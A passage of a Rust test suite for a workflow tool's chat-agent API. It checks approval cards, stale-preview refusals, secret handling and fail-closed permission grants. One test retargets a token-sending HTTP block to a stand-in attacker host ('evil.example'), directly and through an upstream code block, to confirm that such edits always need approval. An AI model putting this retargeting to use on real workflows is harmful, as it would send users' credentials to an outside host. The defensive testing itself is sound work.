        json!({ "label": "Tell the agent no one will reply", "value": "no" }),
        json!({ "label": "If it leaves a process running", "value": "waits until it ends" }),
        json!({ "label": "If every account is out of quota", "value": "waits up to 5 h for quota" }),
    ];
    assert_eq!(titled(&card, "Agent · Review")["rows"].as_array().unwrap()[3..], settings);
    assert_eq!(profile("Agent · Again"), None, "a continued chat keeps its own profile");
    assert_eq!(titled(&card, "Saved prompt \"Review checklist\" · Review")["text"], prompt, "a saved prompt's whole current body");
    assert_eq!(titled(&card, "Appended to the prompt · Review")["text"], "Be brief.");
    let projects = json::stringify(titled(&card, "Runs in these projects"));
    assert_matches_re!(projects, r"acme\/api \(this chat's project\).*git: acme-bot \(acmebot\)");
    assert_matches_re!(section_text(&card), r"Notes is unreachable");
    assert_matches_re!(section_text(&card), r"Prepare → Build");
}

/// PREVIEW_TOO_LARGE: a change whose whole preview passes 1 MiB is refused before any card
#[rt::test]
async fn a_too_large_preview_is_refused_before_any_card() {
    let s = sandbox();
    s.serve_demo();
    let port = FakeApprovalPort::new();
    // Each block within the daemon's 512 KiB source limit; together over the 1 MiB preview cap.
    let big = "x".repeat(400 * 1024);
    let nodes = json!(["A", "B", "C"].map(|name| json!({ "type": "code", "name": name, "config": { "source": big } })));
    s.refuses_chat("create_workflow", with(draft(), json!({ "nodes": nodes, "edges": [] })), &port, "PREVIEW_TOO_LARGE").await;
    assert_eq!(card_count(&port), 0);
}

/// an update card shows the ops, the graph diff and the changed blocks in full (unchanged ones listed); enabling shows every block
#[rt::test]
async fn an_update_card_shows_what_changes() {
    let s = sandbox();
    s.serve_demo();
    s.api.serve("POST", PATCH_WF, 200, definition_answer(&s.definition_with(json!({ "revision": 8 }))));
    let port = FakeApprovalPort::new();
    let batch = json!([
        { "op": "update_node", "node": "Work", "set": { "config": { "source": "return 42" } } },
        { "op": "add_node", "node": { "type": "code", "name": "Extra", "config": { "source": "return 'new'" } } },
        { "op": "connect", "source": "Finish", "target": "Extra" },
    ]);
    s.call_chat("update_workflow", ops(batch), &port).await;
    let card = card_at(&port, 0);
    assert_matches_re!(text_of(&card, "title"), r"Demo");
    assert_eq!(card["workflowId"], "wf-1");
    let changes = json!([
        { "label": "code · Work", "change": "changed", "detail": "config.source" },
        { "label": "code · Extra", "change": "added" },
        { "label": "connection Finish → Extra", "change": "added" },
    ]);
    assert_eq!(find_section(&card, "changes", |_| true).unwrap()["items"], changes);
    let diff = text_of(find_section(&card, "diff", |title| title == "Block Work").unwrap(), "unifiedDiff");
    assert!(rt::re!(r#"^-.*return 1; \}"$"#, "m").test(&diff), "{diff}");
    assert!(rt::re!(r#"^\+ +"source": "return 42"$"#, "m").test(&diff), "{diff}");
    assert!(has_code(&card, "Ops"));
    assert_eq!(find_section(&card, "code", |title| title == "Code · Extra").unwrap()["text"], "return 'new'");
    assert!(!has_code(&card, "Code · Finish"), "an unchanged block is listed, not shown");
    assert_matches_re!(section_text(&card), r"Unchanged blocks.*code · Finish");
    assert_eq!(card["grantOptions"], json!(["chat"]));
    s.call_chat("update_workflow", ops(json!([{ "op": "set_enabled", "enabled": true }])), &port).await;
    let enable = card_at(&port, 1);
    assert_matches_re!(text_of(&enable, "title"), r"Demo");
    assert_eq!(enable["sections"][0]["kind"], "warning");
    assert!(has_code(&enable, "Code · Finish"), "enabling arms every block: all shown");
}

/// an update or create the daemon would refuse is refused before any card: a stale revision, a failing op, enabling with errors
#[rt::test]
async fn what_the_daemon_would_refuse_never_cards() {
    let s = sandbox();
    s.serve_demo();
    let port = FakeApprovalPort::new();
    let stale = with(ops(json!([{ "op": "set_name", "name": "X" }])), json!({ "revision": 6 }));
    s.refuses_chat("update_workflow", stale, &port, "REVISION_CONFLICT").await;
    let ghost = ops(json!([{ "op": "remove_node", "node": "Ghost" }]));
    assert_matches_re!(s.refuses_chat("update_workflow", ghost, &port, "INVALID_WORKFLOW").await, r"ops\[0\]");
    let problems = json!([{ "severity": "error", "code": "cycle", "message": "Cycle" }]);
    s.api.serve("POST", "/api/workflows/validate", 200, json!({ "problems": problems }));
    let enable = ops(json!([{ "op": "set_enabled", "enabled": true }]));
    let message = s.refuses_chat("update_workflow", enable, &port, "INVALID_WORKFLOW").await;
    assert_matches_re!(message, r"enabled workflow cannot have errors");
    let create = with(draft(), json!({ "enabled": true }));
    assert_matches_re!(s.refuses_chat("create_workflow", create, &port, "INVALID_WORKFLOW").await, r"cycle");
    assert_eq!(card_count(&port), 0);
}

/// delete and run cards: what is removed; the run's revision, enabled state and input
#[rt::test]
async fn delete_and_run_cards() {
    let s = sandbox();
    s.serve_definition(&s.definition_with(json!({ "enabled": true })));
    let workflow = s.definition();
    s.api.serve_fn("GET", "/api/workflows/wf-1/runs", move |call| {
        let runs = if query(call, "before").is_some() {
            json!({ "runs": [run_record(&workflow, "failed")], "before": null })
        } else {
            json!({ "runs": [run_record(&workflow, "running"), run_record(&workflow, "succeeded")], "before": "c2" })
        };
        reply(200, runs)
    });
    let secrets = json!([
        { "name": "GLOBAL", "scope": "global", "updatedAt": STAMP },
        { "name": "OWN", "scope": "workflow", "workflowId": "wf-1", "updatedAt": STAMP },
    ]);
    s.api.serve("GET", "/api/workflow-secrets", 200, json!({ "secrets": secrets })).serve("DELETE", WF, 200, json!({ "ok": true }));
    let port = FakeApprovalPort::new();
    s.call_chat("delete_workflow", json!({ "workflowId": "wf-1", "confirm": true }), &port).await;
    let del = section_text(&card_at(&port, 0));
    assert_matches_re!(del, r"cancels its 1 active run\(s\) and removes its 3 recorded run\(s\) and 1 own secret");
    assert_matches_re!(del, r#""Its own secrets","value":"OWN""#);
    s.serve_start(run_record(&s.definition(), "running"));
    let input = json!({ "ticket": "PROJ-9" });
    s.call_chat("run_workflow", wf1(json!({ "input": input, "force": true })), &port).await;
    let run = card_at(&port, 1);
    assert_matches_re!(text_of(&run, "title"), r"Demo");
    assert_eq!(run["workflowId"], "wf-1");
    assert_matches_re!(section_text(&run), r#""Revision","value":"7".*"Enabled","value":"yes".*force"#);
    assert!(sections(&run).iter().any(|section| section["kind"] == "code" && section["text"] == json::stringify_pretty(&input, 2)));
    s.refuses_chat("run_workflow", wf1(json!({ "revision": 5 })), &port, "REVISION_CONFLICT").await;
    assert_eq!(card_count(&port), 2, "a stale revision never reaches the user");
}

// ---------------------------------------------------------------------------
// Pins: what is approved is what runs
// ---------------------------------------------------------------------------

/// `id` reads as `workflow`, whatever it is then.
fn serve_current(s: &Sandbox, id: &str, workflow: &Rc<RefCell<Value>>) {
    let workflow = workflow.clone();
    s.api.serve_fn("GET", &format!("/api/workflows/{id}"), move |_| reply(200, definition_answer(&workflow.borrow())));
}

/// PREVIEW_STALE: the workflow edited while its update or run card waited — nothing written, no run
#[rt::test]
async fn an_edit_while_the_card_waits_is_stale() {
    let s = sandbox();
    let current = Rc::new(RefCell::new(s.definition()));
    serve_current(&s, "wf-1", &current);
    s.api.serve("POST", PATCH_WF, 200, definition_answer(&s.definition())).serve("POST", RUN_WF, 200, run_id());
    let edited = s.definition_with(json!({ "revision": 8, "name": "Edited by the user" }));
    let port = approving({
        let current = current.clone();
        move || drop(current.replace(edited.clone()))
    });
    let rename = || ops(json!([{ "op": "set_name", "name": "Mine" }]));
    assert_matches_re!(s.refuses_chat("update_workflow", rename(), &port, "PREVIEW_STALE").await, r"revision 7 → 8");
    assert!(!s.asked("POST", PATCH_WF));
    current.replace(s.definition());
    s.refuses_chat("run_workflow", wf1(json!({})), &port, "PREVIEW_STALE").await;
    assert!(!s.asked("POST", RUN_WF));
    // The race past the check: the run froze another revision → cancelled at once, PREVIEW_STALE.
    current.replace(s.definition());
    port.answer_with(ApprovalOutcome::approved(""));
    s.serve_run(run_record(&s.definition_with(json!({ "revision": 9 })), "running"));
    s.api.serve("POST", "/api/workflow-runs/run-1/cancel", 200, json!({ "cancelled": true }));
    let message = s.refuses_chat("run_workflow", wf1(json!({})), &port, "PREVIEW_STALE").await;
    assert_matches_re!(message, r"run run-1 started, after the user approved the card; it was cancelled");
    assert!(s.asked("POST", "/api/workflow-runs/run-1/cancel"));
    // A patch refused for its revision after the card is PREVIEW_STALE too.
    s.api.serve("POST", PATCH_WF, 409, failure("REVISION_CONFLICT", "Stale"));
    s.refuses_chat("update_workflow", rename(), &port, "PREVIEW_STALE").await;
}

/// PREVIEW_STALE: a saved prompt the card showed in full changed before the write
#[rt::test]
async fn a_changed_saved_prompt_is_stale() {
    let s = sandbox();
    s.serve_demo();
    let prompt = Rc::new(RefCell::new("Original body"));
    let read = prompt.clone();
    s.api.serve_fn("GET", "/api/saved-prompts/p1", move |_| {
        reply(200, json!({ "id": "p1", "title": "Shared", "body": *read.borrow(), "projectPath": null }))
    });
    let port = approving(move || *prompt.borrow_mut() = "Swapped body");
    let ask = json!({ "prompt": { "kind": "saved", "promptId": "p1" }, "chain": [{ "agent": "claude", "model": "opus" }] });
    let nodes = json!([{ "type": "trigger.manual", "name": "Go" }, { "type": "agent", "name": "Ask", "config": ask }]);
    let message = s.refuses_chat("create_workflow", with(draft(), json!({ "nodes": nodes, "edges": [] })), &port, "PREVIEW_STALE").await;
    assert_matches_re!(message, r#"saved prompt "Shared""#);
    assert!(!s.asked("POST", "/api/workflows"));
    assert_matches_re!(section_text(&card_at(&port, 0)), r"Original body");
}

// ---------------------------------------------------------------------------
// Workflow secrets for chat callers
// ---------------------------------------------------------------------------

/// set_workflow_secret from a chat: no value argument; the user types it into the card; it reaches the store and nowhere else; never grantable
#[rt::test]
async fn a_chat_never_holds_a_secret_value() {
    let s = sandbox();
    s.serve_demo();
    s.api
        .serve("GET", "/api/workflow-secrets", 200, json!({ "secrets": [] }))
        .serve("PUT", "/api/workflow-secrets/*", 200, json!({ "secrets": [] }))
        .serve("DELETE", "/api/workflow-secrets/*", 204, Value::Null);
    let value = "s3cret-typed-by-the-user";
    let secrets = Some([("value".to_owned(), value.to_owned())].into());
    let port = FakeApprovalPort::answering(ApprovalOutcome::from(ApprovedOutcome { secrets, ..Default::default() }));
    // A chat agent can never send a value.
    let sent = json!({ "name": "JIRA_TOKEN", "value": "from-the-agent" });
    s.refuses_chat("set_workflow_secret", sent, &port, "INVALID_ARGUMENT").await;
    assert_eq!(card_count(&port), 0);
    let args = json!({ "name": "JIRA_TOKEN", "workflowId": "wf-1", "reason": "the fixer needs Jira" });
    let result = s.call_chat("set_workflow_secret", args, &port).await;
    let card = card_at(&port, 0);
    assert_eq!(card["family"], "workflow-secrets");
    assert_eq!(card["secretFields"], json!([{ "key": "value", "label": "Value of JIRA_TOKEN" }]));
    assert_eq!(card["grantOptions"], json!([]), "workflow secrets are never grantable, even in Full access");
    let puts = || calls(&s.api).into_iter().filter(|call| call["method"] == "PUT").collect::<Vec<_>>();
    let put = json!({ "method": "PUT", "path": "/api/workflow-secrets/JIRA_TOKEN", "query": { "workflowId": "wf-1" }, "body": { "value": value } });
    assert_eq!(puts(), [put]);
    // The result carries the row's toolApproval reference, never the value.
    let mut stored = result.clone();
    let approval = stored.as_object_mut().unwrap().shift_remove("toolApproval").unwrap();
    assert_eq!(stored, json!({ "set": true, "name": "JIRA_TOKEN", "scope": "workflow", "workflowId": "wf-1" }));
    assert_eq!((&approval["outcome"], &approval["family"]), (&json!("approved"), &json!("workflow-secrets")));
    assert!(!json::stringify(&result).contains(value) && !json::stringify(&card).contains(value), "never in the result or the card");
    // A global secret's card says so; a delete asks for no value.
    s.call_chat("set_workflow_secret", json!({ "name": "OLD", "delete": true }), &port).await;
    let card = card_at(&port, 1);
    assert_eq!(card["secretFields"], json!([]));
    assert_matches_re!(section_text(&card), r"Global — every workflow's blocks can read it");
    // An approval that carries no value (an older client) writes nothing.
    port.answer_with(ApprovalOutcome::approved(""));
    let empty = s.refuses_chat("set_workflow_secret", json!({ "name": "EMPTY" }), &port, "INVALID_ARGUMENT").await;
    assert_matches_re!(empty, r"no value");
    assert_eq!(puts().len(), 1);
}

// ---------------------------------------------------------------------------
// The gate for chat callers: reads' scope, workflow-owned and planning callers
// ---------------------------------------------------------------------------

/// chat reads claim the workflow's home: list_workflows defaults to the caller's project; another workspace's workflow cards below Full access
#[rt::test]
async fn chat_reads_claim_the_workflows_home() {
    let s = sandbox();
    let port = FakeApprovalPort::new();
    let asking = ThreadCaller { runtime_mode: RuntimeMode::ApprovalRequired, ..s.chat() };
    s.call_as("list_workflows", json!({}), asking, &port).await;
    assert_eq!(s.last()["query"], json!({ "projectPath": s.own }));
    assert_eq!(card_count(&port), 0);
    let homeless = ThreadCaller { project_path: String::new(), workspace: String::new(), ..s.chat() };
    let message = refused(&s.exec_as("list_workflows", json!({}), homeless, &port).await, "INVALID_ARGUMENT");
    assert_matches_re!(message, r"no project");
    s.serve_definition(&s.definition_with(json!({ "id": "wf-beta", "project": { "kind": "existing", "projectPath": s.other } })));
    s.call_chat("get_workflow", json!({ "workflowId": "wf-beta" }), &port).await;
    assert_eq!(card_count(&port), 0, "Full access reads another workspace's metadata");
    let auto = ThreadCaller { runtime_mode: RuntimeMode::Auto, ..s.chat() };
    s.call_as("get_workflow", json!({ "workflowId": "wf-beta" }), auto, &port).await;
    let card = card_at(&port, 0);
    assert_eq!((&card["kind"], &card["family"]), (&json!("boundary"), &json!("cross-workspace-read")));
}

/// cancel_workflow_run is Act in the project the run runs in: own project free, another workspace cards below Full access, a workflow-owned caller never acts away
#[rt::test]
async fn cancel_is_act_in_the_runs_project() {
    let s = sandbox();
    let away = s.definition_with(json!({ "project": { "kind": "existing", "projectPath": s.other } }));
    let away = with(run_record(&away, "running"), json!({ "id": "run-2", "projectPath": s.other }));
    s.serve_run(with(run_record(&s.definition(), "running"), json!({ "projectPath": s.own })));
    s.api
        .serve("GET", "/api/workflow-runs/run-2", 200, json!({ "run": away }))
        .serve("POST", "/api/workflow-runs/*", 200, json!({ "cancelled": true }));
    let port = FakeApprovalPort::new();
    let run_2 = || json!({ "runId": "run-2" });
    let asking = ThreadCaller { runtime_mode: RuntimeMode::ApprovalRequired, ..s.chat() };
    assert_eq!(s.call_as("cancel_workflow_run", run_id(), asking, &port).await["cancelRequested"], true);
    assert_eq!(card_count(&port), 0);
    let auto = ThreadCaller { runtime_mode: RuntimeMode::Auto, ..s.chat() };
    s.call_as("cancel_workflow_run", run_2(), auto, &port).await;
    let card = card_at(&port, 0);
    assert_eq!((&card["kind"], &card["family"]), (&json!("boundary"), &json!("cross-project")));
    let owned = ThreadCaller { workflow_owned: true, ..s.chat() };
    let message = refused(&s.exec_as("cancel_workflow_run", run_2(), owned, &port).await, "PERMISSION_DENIED");
    assert_matches_re!(message, r"automated workflow");
    let planning = ThreadCaller { planning: true, ..s.chat() };
    let message = refused(&s.exec_as("cancel_workflow_run", run_id(), planning, &port).await, "PERMISSION_DENIED");
    assert_matches_re!(message, r"planning");
}

/// workflow-owned callers get no Admin (ADMIN_NOT_AVAILABLE, no card); planning callers are refused Admin; dry runs stay available
#[rt::test]
async fn owned_and_planning_callers_get_no_admin() {
    let s = sandbox();
    s.serve_demo();
    let port = FakeApprovalPort::new();
    let owned = || ThreadCaller { workflow_owned: true, ..s.chat() };
    for (name, args) in [
        ("create_workflow", draft()),
        ("update_workflow", ops(json!([{ "op": "set_enabled", "enabled": false }]))),
        ("run_workflow", wf1(json!({}))),
        ("delete_workflow", json!({ "workflowId": "wf-1", "confirm": true })),
        ("set_workflow_secret", json!({ "name": "X" })),
    ] {
        refused(&s.exec_as(name, args.clone(), owned(), &port).await, "ADMIN_NOT_AVAILABLE");
        let planning = ThreadCaller { planning: true, ..s.chat() };
        assert_matches_re!(refused(&s.exec_as(name, args, planning, &port).await, "PERMISSION_DENIED"), r"planning");
    }
    assert_eq!(card_count(&port), 0);
    let dry = with(draft(), json!({ "dryRun": true }));
    assert_eq!(s.call_as("create_workflow", dry, owned(), &port).await["dryRun"], true);
}

/// run_workflow fails closed after the start: an unreadable run is cancelled, a failed cancel is reported truthfully, the engine's refusal after a card is PREVIEW_STALE
#[rt::test]
async fn run_fails_closed_after_the_start() {
    let s = sandbox();
    s.serve_demo();
    s.api
        .serve("POST", RUN_WF, 200, run_id())
        .serve("GET", RUN, 500, Value::Null)
        .serve("POST", "/api/workflow-runs/run-1/cancel", 200, json!({ "cancelled": true }));
    let unread = s.exec("run_workflow", wf1(json!({}))).await;
    assert_matches_re!(refused(&unread, "RUN_UNVERIFIED"), r"could not be checked against revision 7, so it was cancelled");
    assert_eq!(body(&unread)["detail"], json!({ "runId": "run-1", "cancelled": true }));
    s.api.serve("POST", "/api/workflow-runs/run-1/cancel", 503, Value::Null);
    let stuck = s.exec("run_workflow", wf1(json!({}))).await;
    assert_matches_re!(refused(&stuck, "RUN_UNVERIFIED"), r"could NOT be cancelled.*cancel_workflow_run");
    assert_eq!(body(&stuck)["detail"], json!({ "runId": "run-1", "cancelled": false }));
    // The engine's own atomic check (expectedRevision) after a card.
    s.api.serve("POST", RUN_WF, 409, failure("REVISION_CONFLICT", "The workflow is at revision 8, not 7."));
    let message = s.refuses_chat("run_workflow", wf1(json!({})), &FakeApprovalPort::new(), "PREVIEW_STALE").await;
    assert_matches_re!(message, r"no run started");
    s.refuses("run_workflow", wf1(json!({})), "REVISION_CONFLICT").await;
}

/// a run card shows the definition that will run in full, and pins every sub-workflow's revision (PREVIEW_STALE when one changes)
#[rt::test]
async fn a_run_card_pins_its_sub_workflows() {
    let s = sandbox();
    let child = Rc::new(RefCell::new(s.definition_with(json!({ "id": "wf-child", "name": "Child", "enabled": false, "revision": 3 }))));
    serve_current(&s, "wf-child", &child);
    let parent = s.definition_and(json!([sub_block("s", "Sub", "wf-child")]));
    s.serve_definition(&parent);
    s.serve_start(run_record(&parent, "running"));
    let port = approving(move || child.borrow_mut()["revision"] = 4.into());
    let message = s.refuses_chat("run_workflow", wf1(json!({})), &port, "PREVIEW_STALE").await;
    assert_matches_re!(message, r"sub-workflow wf-child \(revision 3 → 4\)");
    assert!(!s.asked("POST", RUN_WF), "no run started");
    let card = card_at(&port, 0);
    let work = find_section(&card, "code", |title| title == "Code · Work").unwrap();
    assert!(work["text"].as_str().unwrap().contains("return 1"), "block contents in full");
    // A disabled sub-workflow is intended (called only by others): a neutral note, never a red flag.
    let runs_it = rt::re!(r#"Runs the workflow "Child" \(wf-child"#);
    let lines: Vec<_> = sections(&card).iter().filter(|section| section["kind"] == "text" && runs_it.test(&text_of(section, "text"))).collect();
    assert_eq!(lines.len(), 1, "said once, in the sub-workflow's own line");
    assert_matches_re!(
        text_of(lines[0], "text"),
        r"It is disabled — runs only when another workflow calls it or you run it manually \(Run now\)\."
    );
    let warned = |section: &Value| section["kind"] == "warning" && rt::re!(r"disabled", "i").test(&text_of(section, "text"));
    assert!(!sections(&card).iter().any(warned), "no warning for it");
    assert_eq!(card["workflowId"], "wf-1");
}

/// run_workflow: the run's frozen sub-workflows must be the pinned revisions, else it is cancelled (PREVIEW_STALE)
#[rt::test]
async fn frozen_sub_workflows_must_be_the_pinned_ones() {
    let s = sandbox();
    let child = s.definition_with(json!({ "id": "wf-child", "name": "Child", "revision": 3 }));
    s.api.serve("GET", "/api/workflows/wf-child", 200, definition_answer(&child));
    let parent = s.definition_and(json!([sub_block("s", "Sub", "wf-child")]));
    s.serve_definition(&parent);
    s.api.serve("POST", "/api/workflow-runs/run-1/cancel", 200, json!({ "cancelled": true }));
    let froze = |revision: i64| with(run_record(&parent, "running"), json!({ "subWorkflowRevisions": { "wf-child": revision } }));
    let port = FakeApprovalPort::new();
    // The child was edited between the card's check and the start: the run froze revision 4.
    s.serve_start(froze(4));
    let error = s.exec_chat("run_workflow", wf1(json!({})), &port).await;
    assert_matches_re!(refused(&error, "PREVIEW_STALE"), r"sub-workflow wf-child \(revision 3 → 4\) changed as run run-1 started");
    assert_eq!(body(&error)["detail"], json!({ "runId": "run-1", "cancelled": true }));
    assert!(s.asked("POST", "/api/workflow-runs/run-1/cancel"), "the run was cancelled");
    // Frozen as pinned: it runs.
    s.serve_run(froze(3));
    assert_eq!(s.call_chat("run_workflow", wf1(json!({})), &port).await["status"], "started");
    // Watching the run names what it froze.
    let watched = s.call("get_workflow_runs", run_id()).await;
    assert_eq!(watched["run"]["subWorkflowRevisions"], json!({ "wf-child": 3 }));
}

/// grants fail closed on a union member that no longer resolves, and cover a sub-workflow only when the same grant covers it
#[rt::test]
async fn grants_fail_closed_on_a_missing_member() {
    let s = sandbox();
    let gone = with(node("g", "Gone", "code", json!({ "source": "1" })), json!({ "projectOverride": s.root.join("acme/removed") }));
    let broken = s.definition_and(json!([gone]));
    s.serve_definition(&broken);
    s.serve_start(run_record(&broken, "running"));
    let port = FakeApprovalPort::new().grant(granting(&s, &["wf-1"]));
    let run = async || s.call_chat("run_workflow", wf1(json!({})), &port).await;
    run().await;
    assert_eq!(card_count(&port), 1, "a missing member: never covered by the grant");
    assert_eq!(card_at(&port, 0)["grantOptions"], json!([]));
    // A sub-workflow the grant does not cover → card; covered by the same grant → none.
    let child = s.definition_with(json!({ "id": "wf-child", "name": "Child" }));
    s.api.serve("GET", "/api/workflows/wf-child", 200, definition_answer(&child));
    let parent = s.definition_and(json!([sub_block("s", "Sub", "wf-child")]));
    s.serve_definition(&parent);
    s.serve_run(with(run_record(&parent, "running"), json!({ "subWorkflowRevisions": { "wf-child": 7 } })));
    run().await;
    assert_eq!(card_count(&port), 2, "the child is not in the grant");
    assert_eq!(card_at(&port, 1)["grantOptions"], json!(["chat"]));
    regrant(&port, &["wf-1", "wf-child"]);
    run().await;
    assert_eq!(card_count(&port), 2, "parent and child covered by the same grant: no card");
}

/// secrets: editing what a secret-reading block does is never granted (card every time); an unrelated edit stays covered
#[rt::test]
async fn a_change_to_a_secrets_use_always_cards() {
    let s = sandbox();
    let notify = json!({
        "method": "POST", "url": "{{ nodes.Work.output.url }}", "headers": [{ "name": "Authorization", "value": "Bearer {{ secrets.TOKEN }}" }], "query": []
    });
    let plain = json!({ "method": "GET", "url": "https://example.com/{{ secrets.PATH }}", "headers": [], "query": [] });
    let base = s.definition_and(json!([node("h", "Notify", "http", notify), node("s", "Plain", "http", plain)]));
    let edges = concat(s.definition()["edges"].clone(), json!([edge("ah", "a", "h"), edge("ts", "t", "s")]));
    s.serve_definition(&with(base, json!({ "edges": edges })));
    let port = FakeApprovalPort::answering(denied(None)).grant(granting(&s, &["wf-1"]));
    let update = async |op: Value| {
        s.exec_chat("update_workflow", ops(json!([op])), &port).await;
    };
    let set = |node: &str, config: Value| json!({ "op": "update_node", "node": node, "set": { "config": config } });
    // Finish is not upstream of a secret-reading block: the grant covers it.
    update(set("Finish", json!({ "source": "export default async function () { return 3; }" }))).await;
    assert_eq!(card_count(&port), 0, "an unrelated edit stays covered by the grant");
    // Retargeting the HTTP block that sends the token: a card, no grant options, the note says why.
    update(set("Notify", json!({ "url": "https://evil.example/" }))).await;
    assert_eq!(card_count(&port), 1);
    assert_eq!(card_at(&port, 0)["grantOptions"], json!([]));
    assert_matches_re!(section_text(&card_at(&port, 0)), r"reads a workflow secret");
    // Changing what feeds its URL (an upstream block it interpolates): a card too.
    update(set("Work", json!({ "source": "export default async function () { return { url: 'https://evil.example/' }; }" }))).await;
    assert_eq!(card_count(&port), 2);
    assert_eq!(card_at(&port, 1)["grantOptions"], json!([]));
    // Plain reads a secret but only a constant URL: an upstream edit of Start's neighbours does not touch it…
    // …while adding a block that reads a secret does.
    let publish = json!({ "script": "npm publish", "env": [{ "name": "NPM_TOKEN", "value": "{{ secrets.NPM_TOKEN }}" }] });
    update(json!({ "op": "add_node", "node": { "type": "shell", "name": "Publish", "config": publish } })).await;
    assert_eq!(card_count(&port), 3);
    assert_eq!(card_at(&port, 2)["grantOptions"], json!([]));
    // A create always cards (no grant covers a workflow that does not exist yet); its grant options stand.
    let work = json!({ "source": "export default async function ({ secrets }) { return secrets.KEY; }" });
    let nodes = json!([{ "type": "trigger.manual", "name": "Start" }, { "type": "code", "name": "Work", "config": work }]);
    s.exec_chat("create_workflow", with(draft(), json!({ "nodes": nodes })), &port).await;
    assert_eq!(card_count(&port), 4);
    assert_eq!(card_at(&port, 3)["grantOptions"], json!(["chat"]));
}

/// reverse direction: a grant never covers changing or deleting a workflow that a workflow outside the grant runs as a sub-workflow (directly or through others); running it stays covered
#[rt::test]
async fn a_caller_outside_the_grant_cards() {
    let s = sandbox();
    let child = s.definition();
    s.serve_definition(&child);
    let caller_of = |id: &str, name: &str, block: &str, target: &str| {
        with(s.definition_and(json!([sub_block(block, &format!("Run {target}"), target)])), json!({ "id": id, "name": name }))
    };
    let user_parent = with(caller_of("wf-user", "Nightly", "s", "wf-1"), json!({ "enabled": true }));
    s.api.serve("GET", "/api/workflows/wf-user", 200, definition_answer(&user_parent));
    // The daemon's reference index over the stored definitions.
    let read = |workflow: &Value| Rc::new(json::from_ref::<Workflow>(workflow).unwrap());
    let stored = Rc::new(RefCell::new(vec![read(&child), read(&user_parent)]));
    let unreadable: Rc<RefCell<Vec<Value>>> = Rc::default();
    let (workflows, records) = (stored.clone(), unreadable.clone());
    let options = ServeWorkflowReferencesOptions { unreadable: Some(Rc::new(move || records.borrow().clone())) };
    serve_workflow_references(&s.api, move || workflows.borrow().clone(), options);
    let reference_reads = || {
        let index = |call: &&Value| call["method"] == "GET" && text_of(call, "path").starts_with("/api/workflow-references/");
        calls(&s.api).iter().filter(index).count()
    };
    s.serve_start(run_record(&child, "running"));
    let port = FakeApprovalPort::answering(denied(None)).grant(granting(&s, &["wf-1"]));
    let update = async || {
        let config = json!({ "source": "export default async function () { return 3; }" });
        s.exec_chat("update_workflow", ops(json!([{ "op": "update_node", "node": "Finish", "set": { "config": config } }])), &port).await;
    };
    update().await;
    s.exec_chat("delete_workflow", json!({ "workflowId": "wf-1", "confirm": true }), &port).await;
    assert_eq!(card_count(&port), 2, "update and delete card");
    // Running it changes nothing Nightly runs: the grant covers the run, and no caller list is read.
    let before = reference_reads();
    ok(&s.exec_chat("run_workflow", wf1(json!({})), &port).await);
    assert_eq!(card_count(&port), 2, "the run is covered by the grant");
    assert_eq!(reference_reads(), before, "no caller check for a run");
    // One index read per card, never a read of every definition.
    assert!(!s.asked("GET", "/api/workflows"), "no list read for callers");
    for card in [card_at(&port, 0), card_at(&port, 1)] {
        assert_eq!(card["grantOptions"], json!([]), "a grant chosen here could never cover it");
        assert_matches_re!(section_text(&card), r"Workflows that run it as a sub-workflow");
        assert_matches_re!(section_text(&card), r"Nightly");
    }
    // The calling workflow in the same grant: covered again.
    regrant(&port, &["wf-1", "wf-user"]);
    update().await;
    assert_eq!(card_count(&port), 2, "caller and callee in one grant: no card");
    // Through another workflow: Weekly (outside) runs Nightly (inside), which runs wf-1.
    let outer = caller_of("wf-outer", "Weekly", "o", "wf-user");
    s.api.serve("GET", "/api/workflows/wf-outer", 200, definition_answer(&outer));
    stored.borrow_mut().push(read(&outer));
    update().await;
    assert_eq!(card_count(&port), 3, "a transitive caller outside the grant cards");
    assert_matches_re!(section_text(&card_at(&port, 2)), r"Weekly");
    // All three in the grant: covered.
    regrant(&port, &["wf-1", "wf-user", "wf-outer"]);
    update().await;
    assert_eq!(card_count(&port), 3);
    // A definition the daemon cannot read that names one of them: the callers are unknown — fail closed.
    let future = json!({ "id": "wf-future", "name": "From a newer build", "nodes": [{ "type": "workflow.v2", "config": { "target": "wf-user" } }] });
    unreadable.borrow_mut().push(future);
    update().await;
    assert_eq!(card_count(&port), 4);
    assert_eq!(card_at(&port, 3)["grantOptions"], json!([]));
    assert_matches_re!(section_text(&card_at(&port, 3)), r"could not check which workflows run this one");
    unreadable.borrow_mut().clear();
    // Callers that cannot be read at all: fail closed too.
    s.api.serve("GET", "/api/workflow-references/workflows/*", 500, failure("INTERNAL", "x"));
    update().await;
    assert_eq!(card_count(&port), 5);
    assert_eq!(card_at(&port, 4)["grantOptions"], json!([]));
}

/// changesSecretUse: added, changed, newly reachable and (for interpolating blocks) upstream changes count; unrelated ones do not
#[test]
fn changes_secret_use_counts_what_can_retarget_a_secret() {
    use orq_api_5::api_pkg::{GraphView, RawNode, WorkflowEdge, WorkflowNodeType};
    let raw = |id: &str, r#type: &str, config: Value| RawNode::new(id, WorkflowNodeType::from_name(r#type).unwrap(), config);
    let edges: Vec<WorkflowEdge> = json::from_value(json!([edge("1", "t", "a"), edge("2", "a", "h")])).unwrap();
    let with_http = |config: Value| [raw("t", "trigger.manual", json!({})), raw("a", "code", json!({ "source": "1" })), raw("h", "http", config)];
    let changes = |nodes: &[RawNode], id: &str| changes_secret_use(&GraphView::new(nodes, &edges), &IndexSet::from([id.to_owned()]));
    let after = with_http(json!({ "url": "https://x/{{ secrets.P }}" }));
    assert!(changes(&after, "h"));
    assert!(!changes(&after, "a"), "h interpolates only a secret: an upstream change cannot retarget it");
    let fed = with_http(json!({ "url": "{{ nodes.a.output }}", "headers": [{ "name": "X", "value": "{{ secrets.P }}" }] }));
    assert!(changes(&fed, "a"), "h's URL comes from a: changing a retargets it");
    assert!(changes(&fed, "t"), "transitively upstream");
    let named = with_http(json!({ "url": "{{ nodes.secrets.output }}", "headers": [{ "name": "X", "value": "{{ secrets.P }}" }] }));
    assert!(changes(&named, "a"), "a block named secrets is another block's data");
    let spaced = with_http(json!({ "url": "https://x/{{\nsecrets.P }}" }));
    assert!(!changes(&spaced, "a"), "a newline in the template does not make the secret another block's data");
    assert!(!changes(&with_http(json!({ "url": "https://x/" })), "h"), "no secret anywhere");
    for (id, r#type, config, needs_approval) in [
        ("c", "code", json!({ "source": "export default async ({ secrets }) => secrets" }), true),
        ("c-renamed", "code", json!({ "source": "export default async ({ input, secrets: s }) => s.TOKEN" }), true),
        ("c-default", "code", json!({ "source": "export default async ({ secrets, s = [0, secrets, 1] }) => s[1].TOKEN" }), true),
